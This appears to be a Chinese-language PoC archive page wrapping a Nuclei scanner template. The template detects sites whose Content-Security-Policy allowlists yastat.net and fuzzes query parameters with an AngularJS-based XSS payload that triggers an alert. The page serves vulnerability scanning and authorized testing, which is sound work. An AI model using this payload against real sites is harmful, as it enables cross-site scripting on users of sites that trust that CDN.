---
title: 'yastat-angular-csp-bypass: Content-Security-Policy Bypass - Yastat Angular'
cve: ''
severity: 中危
type: ''
vendor: ''
product: yastat angular
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/yastat-angular-csp-bypass.yaml
biupoc_url: https://poc.biu.life/ti/YF-zG4Uz78UBtxP-IjZCM5zxv8vsz-mVxYCl5eTf2HYTtMBG2UfSdcSvyUm5O8i0xUi_me8yRKrjA8NQiwgCB0eQFwvNMcsiO_QFaOMvvYvxbTCnFHI7wQ
references:
- https://s4e.io/tools/yastatic-angular-content-security-policy-bypass-scanner
- https://hacktricks.wiki/en/pentesting-web/content-security-policy-csp-bypass/index.html
- https://github.com/bhaveshk90/Content-Security-Policy-CSP-Bypass-Techniques
- https://portswigger.net/research/angularjs-csp-bypass-in-56-characters
- https://blog.huli.tw/2022/09/01/en/angularjs-csp-bypass-cdnjs/
- https://aszx87410.github.io/beyond-xss/en/ch2/csp-bypass/
- https://github.com/Mehdi0x90/Web_Hacking/blob/main/CSP%20Bypass.md
- https://www.cobalt.io/blog/csp-and-bypasses
- https://portswigger.net/research/ambushed-by-angularjs-a-hidden-csp-bypass-in-piwik-pro
- https://infosecwriteups.com/a-bug-hunters-guide-to-csp-bypasses-part-1-69b606fd2699
---

# yastat-angular-csp-bypass: Content-Security-Policy Bypass - Yastat Angular

> 数据来源：[BiuPoC](https://poc.biu.life/ti/YF-zG4Uz78UBtxP-IjZCM5zxv8vsz-mVxYCl5eTf2HYTtMBG2UfSdcSvyUm5O8i0xUi_me8yRKrjA8NQiwgCB0eQFwvNMcsiO_QFaOMvvYvxbTCnFHI7wQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：yastat angular
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

No description available.

## PoC

```yaml
id: yastat-angular-csp-bypass

info:
  name: Content-Security-Policy Bypass - Yastat Angular
  author: renniepak,DhiyaneshDK
  severity: medium
  reference:
    - https://github.com/renniepak/CSPBypass/blob/main/data.tsv
  metadata:
    verified: true
  tags: xss,csp-bypass,yastat-angular,vuln

flow: http(1) && headless(1)

http:
  - method: GET
    path:
      - "{{BaseURL}}"

    matchers:
      - type: word
        part: header
        words:
          - "Content-Security-Policy"
          - "yastat.net"
        condition: and
        internal: true

headless:
  - steps:
      - action: navigate
        args:
          url: "{{BaseURL}}"

      - action: waitdialog
        name: yastat_angular_csp_xss
        args:
          max-duration: 5s

    payloads:
      injection:
        - '<script src="https://yastat.net/s3/milab/js/angular.min.js"></script><div ng-app><input autofocus ng-focus="window=$event.target.ownerDocument.defaultView;window.alert(window.origin);">'

    fuzzing:
      - part: query
        type: replace
        mode: single
        fuzz:
          - "{{url_encode(injection)}}"

    matchers:
      - type: dsl
        dsl:
          - "yastat_angular_csp_xss == true"
# digest: 490a0046304402202c92bd535c1f747a70fa64d89aa5da84c18434e561e0ec40ea3bde96a880568002202b3bdfe1752c71ef38e78f9afccdcb04033c9493e0aeb2f5c14ad637b2dbe7fa:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_yastat-angular-csp-bypass-content-security-policy-bypass-yastat-angular.yaml`](../../pocs/2025/2025_yastat-angular-csp-bypass-content-security-policy-bypass-yastat-angular.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/yastat-angular-csp-bypass.yaml
- https://s4e.io/tools/yastatic-angular-content-security-policy-bypass-scanner
- https://hacktricks.wiki/en/pentesting-web/content-security-policy-csp-bypass/index.html
- https://github.com/bhaveshk90/Content-Security-Policy-CSP-Bypass-Techniques
- https://portswigger.net/research/angularjs-csp-bypass-in-56-characters
- https://blog.huli.tw/2022/09/01/en/angularjs-csp-bypass-cdnjs/
- https://aszx87410.github.io/beyond-xss/en/ch2/csp-bypass/
- https://github.com/Mehdi0x90/Web_Hacking/blob/main/CSP%20Bypass.md
- https://www.cobalt.io/blog/csp-and-bypasses
- https://portswigger.net/research/ambushed-by-angularjs-a-hidden-csp-bypass-in-piwik-pro
- https://infosecwriteups.com/a-bug-hunters-guide-to-csp-bypasses-part-1-69b606fd2699
